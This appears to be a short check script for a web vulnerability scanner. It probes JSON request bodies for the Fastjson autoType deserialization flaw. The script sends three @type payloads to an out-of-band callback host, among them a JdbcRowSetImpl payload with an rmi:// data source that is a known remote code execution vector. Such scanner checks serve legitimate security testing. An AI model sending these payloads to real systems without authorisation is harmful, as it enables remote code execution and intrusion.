// Fastjson autoType (CWE-502): @type payloads whose java.net classes resolve an attacker host
// contact {{oast:fastjson}} (filed when the hit arrives).

fn check(ex) {
    let body = history.request(ex.id).body;
    let trimmed = body;
    trimmed.trim();
    if !trimmed.starts_with("{") {
        return [];
    }
    for b in kg_take([
        "{\"@type\":\"java.net.Inet4Address\",\"val\":\"{{oast:fastjson}}\"}",
        "{\"@type\":\"java.net.InetSocketAddress\"{\"address\":,\"val\":\"{{oast:fastjson}}\"}}",
        "{\"b\":{\"@type\":\"com.sun.rowset.JdbcRowSetImpl\",\"dataSourceName\":\"rmi://{{oast:fastjson}}/kg\",\"autoCommit\":true}}"
    ]) {
        kg_blind(ex.id, "", "", #{body: b, content_type: "application/json"});
    }
    []
}
